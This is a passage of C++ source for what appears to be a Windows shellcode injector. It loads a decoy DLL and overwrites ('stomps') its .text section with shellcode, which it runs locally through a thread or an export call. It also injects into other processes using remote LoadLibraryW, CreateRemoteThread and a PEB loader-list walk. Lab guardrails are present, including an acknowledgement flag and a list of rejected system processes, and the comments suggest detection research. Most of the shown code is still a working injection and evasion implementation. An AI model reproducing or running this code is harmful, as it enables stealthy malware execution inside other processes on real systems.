    if (t.empty() || t.size() > MAX_CFG || (t.size()>=3 && (uint8_t)t[0]==0xEF && (uint8_t)t[1]==0xBB && (uint8_t)t[2]==0xBF)) return JS::Syntax;
    if (!t.empty() && u8u16(t).empty()) return JS::Syntax; // 非 UTF-8（MB_ERR_INVALID_CHARS）
    size_t i = 0;
    auto ws = [&](){ while(i<t.size() && (t[i]==' '||t[i]=='\t'||t[i]=='\n'||t[i]=='\r')) ++i; };
    auto str = [&](std::string& s)->bool {
        if (i>=t.size() || t[i]!='"') return false; ++i; s.clear();
        while (i<t.size() && t[i]!='"') {
            unsigned char c = (unsigned char)t[i++]; if (c < 0x20) return false;
            if (c != '\\') { s.push_back(char(c)); continue; }
            if (i>=t.size()) return false; char e = t[i++];
            switch(e){ case '"': case '\\': case '/': s.push_back(e); break;
                case 'b': s.push_back('\b'); break; case 'f': s.push_back('\f'); break;
                case 'n': s.push_back('\n'); break; case 'r': s.push_back('\r'); break;
                case 't': s.push_back('\t'); break;
                case 'u': { if (i+4>t.size()) return false; uint32_t cp=0;
                    for(int k=0;k<4;++k){ char h=t[i++]; cp<<=4;
                        if(h>='0'&&h<='9') cp|=uint32_t(h-'0'); else if(h>='a'&&h<='f') cp|=uint32_t(h-'a'+10);
                        else if(h>='A'&&h<='F') cp|=uint32_t(h-'A'+10); else return false; }
                    if(cp<0x80) s.push_back(char(cp)); else if(cp<0x800){ s.push_back(char(0xC0|(cp>>6))); s.push_back(char(0x80|(cp&0x3F))); }
                    else { s.push_back(char(0xE0|(cp>>12))); s.push_back(char(0x80|((cp>>6)&0x3F))); s.push_back(char(0x80|(cp&0x3F))); }
                    break; }
                default: return false; }
        }
        if (i>=t.size() || t[i]!='"') return false; ++i; return true;
    };
    ws(); if (i>=t.size() || t[i]!='{') return JS::Syntax; ++i;
    std::vector<std::string> seen; ws();
    if (i<t.size() && t[i]=='}') { ++i; ws(); return i==t.size()?JS::Ok:JS::Syntax; }
    for (;;) {
        ws(); std::string k, v; if (!str(k)) return JS::Syntax;
        if (std::find(seen.begin(), seen.end(), k) != seen.end()) return JS::Syntax; seen.push_back(k);
        ws(); if (i>=t.size() || t[i]!=':') return JS::Syntax; ++i; ws(); if (i>=t.size()) return JS::Syntax;
        bool is_str = (t[i]=='"');
        if (is_str) { if (!str(v)) return JS::Syntax; }
        else { size_t s=i; while(i<t.size() && t[i]!=',' && t[i]!='}' && t[i]!=' ' && t[i]!='\t' && t[i]!='\n' && t[i]!='\r') ++i;
            v=t.substr(s,i-s); if(v.empty()) return JS::Syntax;
            bool okv = (v=="true"||v=="false"||v=="null");
            if(!okv){ okv=true; for(char c:v) if(!((c>='0'&&c<='9')||c=='-'||c=='+'||c=='.'||c=='e'||c=='E')) okv=false; }
            if(!okv) return JS::Syntax; }
        bool known = (k=="shellcode_file"||k=="decoy_dll"||k=="log_level"||k=="target_pid");
        if (known) {
            if (k=="target_pid") { // 仅接受十进制整数（负数/小数留给十进制解析阶段报 E_VERIFY）
                if(is_str || v.find_first_of(".eE+")!=std::string::npos || v=="-") return JS::Type;
                o.pid=v; o.hpid=true;
            } else {
                if(!is_str) return JS::Type;
                if(k=="shellcode_file"){o.sc=v;o.hsc=true;} else if(k=="decoy_dll"){o.dll=v;o.hdll=true;} else {o.lvl=v;o.hlvl=true;}
            }
        } else ++o.unknown;
        ws(); if (i>=t.size()) return JS::Syntax;
        if (t[i]==',') { ++i; continue; }
        if (t[i]=='}') { ++i; break; }
        return JS::Syntax;
    }
    ws(); return i==t.size()?JS::Ok:JS::Syntax;
}

// 配置与命令行合并：命令行 > 环境变量 > JSON > 编译宏；来源用于区分 CLI(1) 与其他(3) 数字错误。
struct Opt { std::wstring sc, dll, lab; std::string lvl="INFO", mode="stomp", trig="thread", exp;
    uint32_t pid=0, wait=5000; bool xproc=false, keep=false, ack=false, self=false, help=false; };
struct Cli { std::wstring cfg, sc, dll, lab, pid; std::string lvl, mode, trig, exp;
    bool hcfg=false, hsc=false, hdll=false, hlab=false, hpid=false, hlvl=false, hmode=false, htrig=false, hexp=false, hwait=false;
    bool keep=false, ack=false, self=false, help=false; uint32_t wait=5000; };
static bool u32dec(const std::string& s, uint32_t& v) {
    if(s.empty()||s.size()>10) return false; uint64_t a=0;
    for(char c:s){ if(c<'0'||c>'9') return false; a=a*10+uint64_t(c-'0'); if(a>0xFFFFFFFFULL) return false; }
    v=uint32_t(a); return true;
}
static bool envw(const wchar_t* n, std::wstring& v) {
    DWORD c = GetEnvironmentVariableW(n, nullptr, 0); if (c <= 1) return false; // 未设置/空串视为缺项
    v.resize(c-1); DWORD got = GetEnvironmentVariableW(n, &v[0], c); if (!got || got >= c) return false;
    v.resize(got); return true;
}
static int parse_cli(int argc, wchar_t** argv, Cli& c) {
    for (int i=1; i<argc; ++i) {
        std::string a = u16u8(argv[i]);
        auto val = [&](std::wstring& dst)->bool { // 取下一个宽字符参数，缺值按 E_ARG(1) 退出
            if (i+1>=argc) { log_line("ERROR","fatal",1,"missing value for "+a,"E_ARG"); return false; }
            dst = argv[++i]; return true; };
        std::wstring w;
        if(a=="--config"){ if(!val(c.cfg)) return 1; c.hcfg=true; }
        else if(a=="--shellcode"){ if(!val(c.sc)) return 1; c.hsc=true; }
        else if(a=="--decoy"){ if(!val(c.dll)) return 1; c.hdll=true; }
        else if(a=="--lab-dir"){ if(!val(c.lab)) return 1; c.hlab=true; }
        else if(a=="--pid"){ if(!val(c.pid)) return 1; c.hpid=true; }
        else if(a=="--log-level"||a=="--mode"||a=="--trigger"||a=="--export"||a=="--wait-ms"){
            if(!val(w)) return 1; std::string s = u16u8(w);
            if(a=="--log-level"){c.lvl=s;c.hlvl=true;} else if(a=="--mode"){c.mode=s;c.hmode=true;}
            else if(a=="--trigger"){c.trig=s;c.htrig=true;} else if(a=="--export"){c.exp=s;c.hexp=true;}
            else { if(!u32dec(s,c.wait)||c.wait<100||c.wait>600000){ log_line("ERROR","fatal",1,"invalid --wait-ms","E_ARG"); return 1; } c.hwait=true; }
        }
        else if(a=="--keep-decoy") c.keep=true; else if(a=="--lab-ack") c.ack=true;
        else if(a=="--selftest") c.self=true; else if(a=="--help") c.help=true;
        else { log_line("ERROR","fatal",1,"unknown argument: "+a,"E_ARG"); return 1; }
    }
    return 0;
}
static int resolve(const Cli& c, Opt& o) {
    o.mode=c.hmode?c.mode:"stomp"; o.trig=c.htrig?c.trig:"thread"; o.keep=c.keep; o.ack=c.ack;
    o.self=c.self; o.help=c.help; o.wait=c.hwait?c.wait:5000; o.exp=c.hexp?c.exp:"";
    if((o.mode!="stomp" && o.mode!="phantom") || (o.trig!="thread" && o.trig!="export")) {
        log_line("ERROR","fatal",1,"invalid --mode or --trigger","E_ARG"); return 1; }
    // 配置入口：--config > CSKF_CONFIG > 默认 ./cskf.json；显式指定但不存在退出 1（E_ARG）。
    std::wstring cfg; bool explicit_cfg=false;
    if(c.hcfg){cfg=c.cfg;explicit_cfg=true;} else if(envw(L"CSKF_CONFIG",cfg)) explicit_cfg=true;
    else cfg=u8u16(CSKF_CONFIG_DEFAULT);
    if(cfg.size()>MAX_PATH_LEN){ log_line("ERROR","fatal",1,"config path too long","E_ARG"); return 1; }
    JV js; std::vector<uint8_t> cb; DWORD ce=0;
    if (read_all(cfg, MAX_CFG, cb, ce)) {
        JS st = parse_json(std::string(reinterpret_cast<char*>(cb.data()), cb.size()), js);
        if(st==JS::Syntax){ log_line("ERROR","fatal",3,"invalid JSON config","E_JSON"); return 3; }
        if(st==JS::Type){ log_line("ERROR","fatal",3,"JSON field type mismatch","E_VERIFY"); return 3; }
        if(js.unknown) log_line("WARN","config.unknown",0,"ignored unknown JSON keys: "+std::to_string(js.unknown));
    } else if (explicit_cfg || (ce!=ERROR_FILE_NOT_FOUND && ce!=ERROR_PATH_NOT_FOUND)) {
        int rc = (wrc(ce)==4) ? 4 : 1;
        log_fail(rc, rc==4?"E_PERM":"E_ARG", "config.load", "config read failed", ce); return rc;
    }
    std::wstring ev;
    auto pick = [&](bool hc,const std::wstring& cv,const wchar_t* en,bool hj,const std::string& jv,const char* def)->std::wstring{
        if(hc) return cv; if(envw(en,ev)) return ev; if(hj) return u8u16(jv); return u8u16(def); };
    o.sc  = pick(c.hsc,c.sc,L"CSKF_SHELLCODE_FILE",js.hsc,js.sc,CSKF_SHELLCODE_FILE_DEFAULT);
    o.dll = pick(c.hdll,c.dll,L"CSKF_DECOY_DLL",js.hdll,js.dll,CSKF_DECOY_DLL_DEFAULT);
    o.lvl = c.hlvl ? c.lvl : (envw(L"CSKF_LOG_LEVEL",ev) ? u16u8(ev) : (js.hlvl ? js.lvl : CSKF_LOG_LEVEL_DEFAULT));
    g_lvl = o.lvl.c_str();
    o.lab = c.hlab ? c.lab : u8u16("./phantom");
    std::string ps; int origin=0; // 0=仅编译宏默认, 1=CLI, 2=env, 3=JSON
    if(c.hpid){ps=u16u8(c.pid);origin=1;} else if(envw(L"CSKF_TARGET_PID",ev)){ps=u16u8(ev);origin=2;}
    else if(js.hpid){ps=js.pid;origin=3;} else { char b[32]; snprintf(b,sizeof(b),"%d",(int)CSKF_TARGET_PID_DEFAULT); ps=b; }
    if(!u32dec(ps,o.pid)){ int rc=origin==1?1:3; log_line("ERROR","fatal",rc,"invalid target_pid",origin==1?"E_ARG":"E_VERIFY"); return rc; }
    o.xproc = (origin!=0);
    if(o.sc.empty()||o.dll.empty()||o.lab.empty()||o.sc.size()>MAX_PATH_LEN||o.dll.size()>MAX_PATH_LEN||o.lab.size()>MAX_PATH_LEN){
        log_line("ERROR","fatal",1,"invalid path length","E_ARG"); return 1; }
    if(o.lvl!="DEBUG"&&o.lvl!="INFO"&&o.lvl!="WARN"&&o.lvl!="ERROR"){ log_line("ERROR","fatal",1,"invalid log_level","E_ARG"); return 1; }
    if(o.xproc && (o.pid==0 || o.pid==4 || o.pid==GetCurrentProcessId())){ log_line("ERROR","fatal",1,"target PID rejected","E_ARG"); return 1; }
    if(o.mode=="phantom" && o.xproc){ log_line("ERROR","fatal",1,"phantom mode is local-only","E_ARG"); return 1; }
    if(o.trig=="export" && o.exp.empty()){ log_line("ERROR","fatal",1,"--export required","E_ARG"); return 1; }
    if(is_sys_dir(o.dll)){ log_line("ERROR","fatal",1,"decoy DLL in system directory rejected","E_ARG"); return 1; }
    if(!o.self && !o.help && !o.ack){ log_line("ERROR","fatal",1,"--lab-ack required","E_ARG"); return 1; }
    o.dll = full_path(o.dll); // 远程 LoadLibraryW 与 PEB FullDllName 比对统一使用绝对路径
    return 0;
}

// PE 解析：校验 DOS/PE32+ AMD64 头，定位 .text；usable=min(SizeOfRawData, align_up(VirtualSize,SectionAlignment))。
// 同时检查 VirtualAddress+节长度<=SizeOfImage、PointerToRawData+SizeOfRawData<=文件大小（file_size>0）。
struct PE { uint32_t img=0, align=0x1000, rva=0, vsz=0, rsz=0, rptr=0, usable=0, exp_rva=0, exp_sz=0; };
static uint32_t align_up(uint32_t v, uint32_t a) { return a ? uint32_t((uint64_t(v)+a-1)/a*a) : v; }
static bool parse_pe(const std::vector<uint8_t>& b, uint64_t fsz, const char* sec, PE& o, std::string& why) {
    if(b.size()<sizeof(IMAGE_DOS_HEADER)) { why="DOS header truncated"; return false; }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(b.data());
    if(dos->e_magic!=IMAGE_DOS_SIGNATURE) { why="MZ missing"; return false; }
    long lf = dos->e_lfanew;
    if(lf<0x40 || lf>0x10000000 || uint64_t(lf)+sizeof(IMAGE_NT_HEADERS64)>b.size()) { why="invalid e_lfanew"; return false; }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(b.data()+lf);
    if(nt->Signature!=IMAGE_NT_SIGNATURE || nt->FileHeader.Machine!=IMAGE_FILE_MACHINE_AMD64 ||
       nt->OptionalHeader.Magic!=IMAGE_NT_OPTIONAL_HDR64_MAGIC) { why="not PE32+ AMD64"; return false; }
    uint16_t ns = nt->FileHeader.NumberOfSections;
    if(ns==0 || ns>96) { why="invalid section count"; return false; }
    size_t so = size_t(lf)+sizeof(IMAGE_NT_HEADERS64);
    if(so+size_t(ns)*sizeof(IMAGE_SECTION_HEADER)>b.size()) { why="section table truncated"; return false; }
    o.img = nt->OptionalHeader.SizeOfImage;
    o.align = nt->OptionalHeader.SectionAlignment ? nt->OptionalHeader.SectionAlignment : 0x1000;
    o.exp_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    o.exp_sz  = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    for(uint16_t i=0;i<ns;++i) {
        const auto* s = reinterpret_cast<const IMAGE_SECTION_HEADER*>(b.data()+so+i*sizeof(IMAGE_SECTION_HEADER));
        char nm[9] = {}; memcpy(nm,s->Name,8);
        if(strcmp(nm,sec)!=0) continue;
        o.rva=s->VirtualAddress; o.vsz=s->Misc.VirtualSize; o.rsz=s->SizeOfRawData; o.rptr=s->PointerToRawData;
        uint32_t vs = o.vsz ? o.vsz : o.rsz;
        uint32_t mapped = align_up(std::max(vs,o.rsz), o.align);
        if(o.rva==0 || uint64_t(o.rva)+mapped>o.img) { why="section range exceeds SizeOfImage"; return false; }
        if(fsz>0 && uint64_t(o.rptr)+o.rsz>fsz) { why="section raw data exceeds file size"; return false; }
        o.usable = std::min(o.rsz, align_up(vs,o.align));
        if(!o.usable) { why="section usable size is zero"; return false; }
        return true;
    }
    why = std::string("section not found: ")+sec; return false;
}
using ReadFn = bool (*)(uintptr_t, void*, size_t, void*);
static bool read_local(uintptr_t a, void* d, size_t n, void*) { memcpy(d, reinterpret_cast<const void*>(a), n); return true; }
struct RCtx { HANDLE h; DWORD err; };
static bool read_rem(uintptr_t a, void* d, size_t n, void* c) {
    auto* rc = static_cast<RCtx*>(c); DWORD got=0;
    if(!ReadProcessMemory(rc->h,reinterpret_cast<LPCVOID>(a),d,DWORD(n),&got) || got!=n) { rc->err=GetLastError(); return false; }
    return true;
}
static bool parse_pe_mem(ReadFn fn, void* ctx, uintptr_t base, const char* sec, PE& o, std::string& why) {
    IMAGE_DOS_HEADER dos = {};
    if(!fn(base,&dos,sizeof(dos),ctx) || dos.e_magic!=IMAGE_DOS_SIGNATURE || dos.e_lfanew<0x40 || dos.e_lfanew>0x10000000)
        { why="cannot read DOS header from module"; return false; }
    IMAGE_NT_HEADERS64 nt = {};
    if(!fn(base+dos.e_lfanew,&nt,sizeof(nt),ctx) || nt.Signature!=IMAGE_NT_SIGNATURE || nt.FileHeader.NumberOfSections>96)
        { why="cannot read NT headers from module"; return false; }
    // 组装连续缓冲：前 64 字节放 DOS 头并把 e_lfanew 重定位为 64，随后接 NT 头与节表，供 parse_pe 统一解析。
    size_t hlen = sizeof(IMAGE_NT_HEADERS64)+size_t(nt.FileHeader.NumberOfSections)*sizeof(IMAGE_SECTION_HEADER);
    std::vector<uint8_t> buf(64+hlen);
    memcpy(buf.data(),&dos,sizeof(dos)); LONG off=64; memcpy(buf.data()+0x3C,&off,4);
    if(!fn(base+dos.e_lfanew,buf.data()+64,hlen,ctx)) { why="cannot read section table"; return false; }
    return parse_pe(buf,0,sec,o,why);
}
// 跨进程按名字解析导出 RVA；拒绝转发导出（RVA 位于导出目录内）。
static bool export_remote(HANDLE h, uintptr_t base, const PE& pe, const std::string& name, uint32_t& rva, std::string& why, DWORD& err) {
    if(!pe.exp_rva || !pe.exp_sz) { why="no export directory"; return false; }
    IMAGE_EXPORT_DIRECTORY ed = {}; RCtx ctx{h,0};
    if(!read_rem(base+pe.exp_rva,&ed,sizeof(ed),&ctx) || !ed.NumberOfNames || ed.NumberOfNames>65536 || ed.NumberOfFunctions>65536)
        { err=ctx.err; why="read export dir failed"; return false; }
    std::vector<uint32_t> nm(ed.NumberOfNames), fn(ed.NumberOfFunctions); std::vector<uint16_t> ord(ed.NumberOfNames);
    if(!read_rem(base+ed.AddressOfNames,nm.data(),nm.size()*4,&ctx) ||
       !read_rem(base+ed.AddressOfNameOrdinals,ord.data(),ord.size()*2,&ctx) ||
       !read_rem(base+ed.AddressOfFunctions,fn.data(),fn.size()*4,&ctx)) { err=ctx.err; why="read export arrays failed"; return false; }
    for(uint32_t i=0;i<ed.NumberOfNames;++i) {
        char s[256] = {}; if(!read_rem(base+nm[i],s,sizeof(s),&ctx)) { err=ctx.err; why="read export name failed"; return false; }
        s[255]=0; if(strcmp(s,name.c_str())!=0) continue;
        if(ord[i]>=ed.NumberOfFunctions) { why="ordinal out of bounds"; return false; }
        uint32_t f = fn[ord[i]];
        if(f>=pe.exp_rva && f<pe.exp_rva+pe.exp_sz) { why="forwarder export rejected"; return false; }
        rva=f; return true;
    }
    why="export not found"; return false;
}

// 清理守卫：异常/失败时先临时设回 PAGE_READWRITE、恢复原字节，再恢复原保护；线程仍活跃时先 disarm。
struct Guard {
    HANDLE h=nullptr; uintptr_t a=0; size_t len=0; DWORD oldp=0; std::vector<uint8_t> saved; bool armed=false;
    bool restore(std::string& why) {
        if(!armed) return true; armed=false; DWORD tmp=0;
        BOOL okp = h ? VirtualProtectEx(h,reinterpret_cast<LPVOID>(a),len,PAGE_READWRITE,&tmp)
                     : VirtualProtect(reinterpret_cast<LPVOID>(a),len,PAGE_READWRITE,&tmp);
        if(!okp){ why="reprotect RW failed"; return false; }
        bool okw=true;
        if(h){ DWORD w=0; okw=WriteProcessMemory(h,reinterpret_cast<LPVOID>(a),saved.data(),DWORD(saved.size()),&w) && w==saved.size(); }
        else memcpy(reinterpret_cast<void*>(a),saved.data(),saved.size());
        BOOL okr = h ? VirtualProtectEx(h,reinterpret_cast<LPVOID>(a),len,oldp,&tmp)
                     : VirtualProtect(reinterpret_cast<LPVOID>(a),len,oldp,&tmp);
        if(!okw || !okr){ why="restore bytes or original protection failed"; return false; }
        return true;
    }
    ~Guard(){ if(armed){ std::string ig; restore(ig); } }
};
struct ModGuard { HMODULE h=nullptr; bool keep=false; ~ModGuard(){ if(h && !keep) FreeLibrary(h); } };
// 保护按整页生效，写点可能跨页：把写入区间向上对齐到页边界。
static void page_region(uintptr_t a, size_t need, uintptr_t& start, size_t& len) {
    SYSTEM_INFO si={}; GetSystemInfo(&si); uintptr_t p=si.dwPageSize;
    start = a & ~(p-1); len = size_t(((a-start)+need+p-1)/p*p);
}
static bool exec_prot(DWORD p) { return p==PAGE_EXECUTE_READ || p==PAGE_EXECUTE_READWRITE || p==PAGE_EXECUTE_WRITECOPY; }
static std::string hex32(DWORD v) { char b[16]; snprintf(b,sizeof(b),"%lx",(unsigned long)v); return std::string("0x")+b; }
static std::string hexu(uint32_t v) { char b[16]; snprintf(b,sizeof(b),"%x",v); return std::string("0x")+b; }

// 本进程 stomp：LoadLibraryW → PE 解析 → 页对齐保护 RW → memcpy → FlushInstructionCache → RX → 触发 → 恢复。
static int run_local(const Opt& o, const std::vector<uint8_t>& sc, const std::vector<uint8_t>& dll, const PE& pef) {
    HMODULE m = LoadLibraryW(o.dll.c_str());
    if(!m){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"LoadLibraryW failed"); return wrc(e); }
    ModGuard mg{m,false}; uintptr_t base=reinterpret_cast<uintptr_t>(m);
    PE pem={}; std::string why;
    if(!parse_pe_mem(read_local,nullptr,base,".text",pem,why) || pem.rva!=pef.rva || pem.rsz!=pef.rsz){
        log_fail(3,"E_VERIFY","decoy.parsed","loaded module differs from decoy file or PE parse failed: "+why); return 3; }
    uint32_t rva=pem.rva; // --trigger export 时改为导出入口 RVA
    if(o.trig=="export") {
        FARPROC fp=GetProcAddress(m,o.exp.c_str());
        if(!fp){ log_fail(1,"E_NOT_FOUND","decoy.parsed","export not found in loaded decoy"); return 1; }
        rva=uint32_t(reinterpret_cast<uintptr_t>(fp)-base);
    }
    uint64_t end=uint64_t(pem.rva)+pem.usable;
    if(rva<pem.rva || uint64_t(rva)+sc.size()>end){
        log_fail(3,"E_VERIFY","write.fail","payload exceeds .text usable range"); return 3; }
    uintptr_t at=base+rva, reg=0; size_t rlen=0; page_region(at,sc.size(),reg,rlen);
    std::string disk=sha256(dll.data()+pef.rptr,pef.usable);
    log_line("INFO","image.hash.before",0,"loaded image code page matches disk: mem="+
             sha256(reinterpret_cast<const void*>(base+pem.rva),pem.usable).substr(0,8)+" disk="+disk.substr(0,8));
    DWORD oldp=0;
    if(!VirtualProtect(reinterpret_cast<LPVOID>(reg),rlen,PAGE_READWRITE,&oldp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtect RW failed"); return wrc(e); }
    Guard g{nullptr,reg,rlen,oldp,{},false};
    g.saved.assign(reinterpret_cast<const uint8_t*>(reg),reinterpret_cast<const uint8_t*>(reg)+rlen);
    g.armed = true;
    if(!exec_prot(oldp)){ log_fail(3,"E_VERIFY","protect.fail",".text original protection is not executable"); return 3; }
    memcpy(reinterpret_cast<void*>(at),sc.data(),sc.size());
    log_line("INFO","write.ok",0,"stub written into loaded .text","",(long long)sc.size());
    // 修改代码后必须刷新指令缓存；失败只告警，不中止（CPU 可能执行旧缓存）。
    if(!FlushInstructionCache(GetCurrentProcess(),reinterpret_cast<LPCVOID>(at),sc.size()))
        log_line("WARN","flush.warn",0,"FlushInstructionCache failed",ec("E_INTERNAL","FlushInstructionCache",GetLastError()));
    else log_line("INFO","flush.ok",0,"instruction cache flushed");
    DWORD tmp=0;
    if(!VirtualProtect(reinterpret_cast<LPVOID>(reg),rlen,PAGE_EXECUTE_READ,&tmp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtect RX failed"); return wrc(e); }
    log_line("INFO","protect.ok",0,"protection changed: RW -> PAGE_EXECUTE_READ (0x20)");
    log_line("INFO","image.hash.mismatch",0,"loaded image code page diverges from disk: mem="+
             sha256(reinterpret_cast<const void*>(base+pem.rva),pem.usable).substr(0,8)+" disk="+disk.substr(0,8));
    if(o.trig=="thread") {
        HANDLE t=CreateThread(nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(at),reinterpret_cast<LPVOID>(at),0,nullptr);
        if(!t){ DWORD e=GetLastError(); log_win("ERROR","thread.create_fail",e,"CreateThread failed"); return wrc(e); }
        log_line("INFO","thread.created",0,"thread created at stomped .text");
        DWORD w=WaitForSingleObject(t,o.wait), code=0;
        if(w==WAIT_TIMEOUT && GetExitCodeThread(t,&code) && code==STILL_ACTIVE) {
            log_line("WARN","thread.wait",2,"thread still active after timeout; skip restore and unload","E_TIMEOUT");
            g.disarm(); mg.keep=true; CloseHandle(t); return 2; // 不恢复正在执行的代码页
        }
        if(w==WAIT_FAILED){ DWORD e=GetLastError(); log_line("ERROR","thread.wait",2,"WaitForSingleObject failed",ec("E_INTERNAL","WaitForSingleObject",e)); CloseHandle(t); return 2; }
        GetExitCodeThread(t,&code); CloseHandle(t);
        log_line(code==0?"INFO":"WARN","thread.exited",0,"thread exited: code="+hex32(code));
    } else { // 覆盖导出函数触发：CFG 位图/CET 影子栈可能阻断此间接调用
        reinterpret_cast<void (__stdcall*)()>(at)();
        log_line("INFO","thread.exited",0,"export stub returned");
    }
    std::string why2;
    if(!g.restore(why2)){ log_fail(2,"E_INTERNAL","cleanup.restored",why2); return 2; }
    log_line("INFO","cleanup.restored",0,"original bytes and protection restored");
    return 0; // mg 析构 FreeLibrary
}

// 跨进程：OpenProcess → 远程 LoadLibraryW → NtQueryInformationProcess(PEB) → 枚举 InLoadOrderModuleList
// 定位 DllBase → VirtualProtectEx/WriteProcessMemory/FlushInstructionCache/CreateRemoteThread → 恢复。
struct PBI { PVOID r1; PVOID peb; PVOID r2[2]; ULONG_PTR pid, ppid; }; // 自定义结构避免 winternl.h 冲突
static bool peb_module(HANDLE h, uintptr_t peb, const std::wstring& want, uintptr_t& base) {
    RCtx c{h,0}; uint8_t p[8]={}, head[16]={};
    if(!read_rem(peb+0x18,p,8,&c)) return false; // PEB+0x18: PEB_LDR_DATA*
    uintptr_t ldr=0; memcpy(&ldr,p,8); if(!ldr || !read_rem(ldr+0x10,head,16,&c)) return false; // +0x10 InLoadOrderModuleList
    uintptr_t cur=0, first=0; memcpy(&cur,head,8); first=cur; if(!cur) return false;
    for(int n=0;n<2048;++n) {
        uint8_t e[0x78]={}; if(!read_rem(cur,e,sizeof(e),&c)) return false;
        uintptr_t b=0, na=0; uint16_t nl=0;
        memcpy(&b,e+0x30,8); memcpy(&nl,e+0x48,2); memcpy(&na,e+0x48+4,8); // +0x30 DllBase, +0x48 FullDllName
        if(b && na && nl>=2 && nl<=1024) {
            std::vector<uint8_t> nb(nl+2);
            if(read_rem(na,nb.data(),nb.size(),&c)) {
                std::wstring w(nl/2, L'\0'); memcpy(&w[0],nb.data(),nl); // 避免未对齐的 wchar_t 读取
                if(_wcsicmp(w.c_str(),want.c_str())==0) { base=b; return true; }
            }
        }
        uintptr_t next=0; memcpy(&next,e,8); if(!next || next==first) break; cur=next;
    }
    return false;
}
static int remote_call(HANDLE h, const char* api, uintptr_t arg, uint32_t wait, DWORD& code) {
    HMODULE k=GetModuleHandleW(L"kernel32.dll"); FARPROC f=k?GetProcAddress(k,api):nullptr;
    if(!f) return 3;
    HANDLE t=CreateRemoteThread(h,nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(f),reinterpret_cast<LPVOID>(arg),0,nullptr);
    if(!t) return wrc(GetLastError());
    DWORD w=WaitForSingleObject(t,wait);
    if(w==WAIT_TIMEOUT){ GetExitCodeThread(t,&code); CloseHandle(t); return 2; }
    if(w==WAIT_FAILED){ DWORD e=GetLastError(); CloseHandle(t); return wrc(e); }
    GetExitCodeThread(t,&code); CloseHandle(t); return 0;
}
static int run_remote(const Opt& o, const std::vector<uint8_t>& sc, const std::vector<uint8_t>& dll, const PE& pef) {
    constexpr DWORD ACC = PROCESS_QUERY_INFORMATION|PROCESS_QUERY_LIMITED_INFORMATION|PROCESS_VM_READ|
                          PROCESS_VM_WRITE|PROCESS_VM_OPERATION|PROCESS_CREATE_THREAD; // 0x143A
    HANDLE h=OpenProcess(ACC,FALSE,o.pid);
    if(!h){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"OpenProcess failed"); return wrc(e); }
    struct PH { HANDLE h; ~PH(){ if(h) CloseHandle(h); } } ph{h};
    wchar_t img[MAX_PATH+1]={}; DWORD il=MAX_PATH; // 关键进程名护栏（不按映像名批量操作）
    if(QueryFullProcessImageNameW(h,0,img,&il)) {
        std::wstring low(img,il); for(wchar_t& c:low) c=(wchar_t)towlower(c);
        const wchar_t* bad[]={L"\\system32\\lsass.exe",L"\\system32\\csrss.exe",L"\\system32\\smss.exe",
                              L"\\system32\\wininit.exe",L"\\system32\\services.exe",L"\\system32\\winlogon.exe"};
        for(const wchar_t* b:bad) if(low.find(b)!=std::wstring::npos){ log_fail(1,"E_ARG","load.fail","critical system process rejected"); return 1; }
    }
    USHORT pm=0,nm=0,sp=0,sn=0;
    if(!IsWow64Process2(h,&pm,&nm)){ DWORD e=GetLastError(); log_win("ERROR","arch.fail",e,"IsWow64Process2(target) failed"); return wrc(e); }
    if(!IsWow64Process2(GetCurrentProcess(),&sp,&sn) || pm!=IMAGE_FILE_MACHINE_AMD64 || sp!=IMAGE_FILE_MACHINE_AMD64 ||
       nm!=IMAGE_FILE_MACHINE_AMD64 || sn!=IMAGE_FILE_MACHINE_AMD64){
        log_fail(3,"E_VERIFY","arch.fail","injector and target must be native AMD64"); return 3; }
    log_line("INFO","arch.ok",0,"injector and target are native AMD64");
    // 远程写 DLL 路径并远线程调用 LoadLibraryW（产生 Sysmon 7 ImageLoaded 与 8 CreateRemoteThread）。
    std::wstring path=o.dll; DWORD pb=DWORD((path.size()+1)*sizeof(wchar_t)), bw=0;
    LPVOID rp=VirtualAllocEx(h,nullptr,pb,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE);
    if(!rp){ DWORD e=GetLastError(); log_win("ERROR","write.fail",e,"VirtualAllocEx for DLL path failed"); return wrc(e); }
    if(!WriteProcessMemory(h,rp,path.c_str(),pb,&bw) || bw!=pb){
        DWORD e=GetLastError(); log_win("ERROR","write.fail",e,"WriteProcessMemory DLL path failed"); VirtualFreeEx(h,rp,0,MEM_RELEASE); return wrc(e); }
    DWORD lc=0; int lrc=remote_call(h,"LoadLibraryW",reinterpret_cast<uintptr_t>(rp),o.wait,lc);
    if(lrc!=0){ log_fail(lrc,lrc==2?"E_TIMEOUT":"E_INTERNAL","load.fail","remote LoadLibraryW failed or timed out");
        if(lc!=STILL_ACTIVE) VirtualFreeEx(h,rp,0,MEM_RELEASE); return lrc; } // 加载线程未退出时不释放路径
    VirtualFreeEx(h,rp,0,MEM_RELEASE);
    log_line("INFO","load.ok",0,"remote LoadLibraryW returned; resolving module base via PEB Ldr");
    // 不用 GetExitCodeThread 回传 HMODULE：x64 下 32 位 DWORD 会截断地址，改为枚举 PEB Ldr。
    HMODULE nt=GetModuleHandleW(L"ntdll.dll");
    auto qip=nt?reinterpret_cast<LONG(WINAPI*)(HANDLE,ULONG,PVOID,ULONG,PULONG)>(GetProcAddress(nt,"NtQueryInformationProcess")):nullptr;
    if(!qip){ log_fail(3,"E_VERIFY","ldr.miss","NtQueryInformationProcess unavailable"); return 3; }
    PBI pbi={}; ULONG rl=0; LONG st=qip(h,0,&pbi,sizeof(pbi),&rl);
    if(st<0 || !pbi.peb){ log_fail(2,"E_INTERNAL","ldr.miss","NtQueryInformationProcess failed",DWORD(st)); return 2; }
    uintptr_t mb=0;
    if(!peb_module(h,reinterpret_cast<uintptr_t>(pbi.peb),o.dll,mb)){
        log_fail(3,"E_VERIFY","ldr.miss","decoy module not found in target PEB Ldr"); return 3; }
    log_line("INFO","ldr.found",0,"module base located via PEB Ldr enumeration");
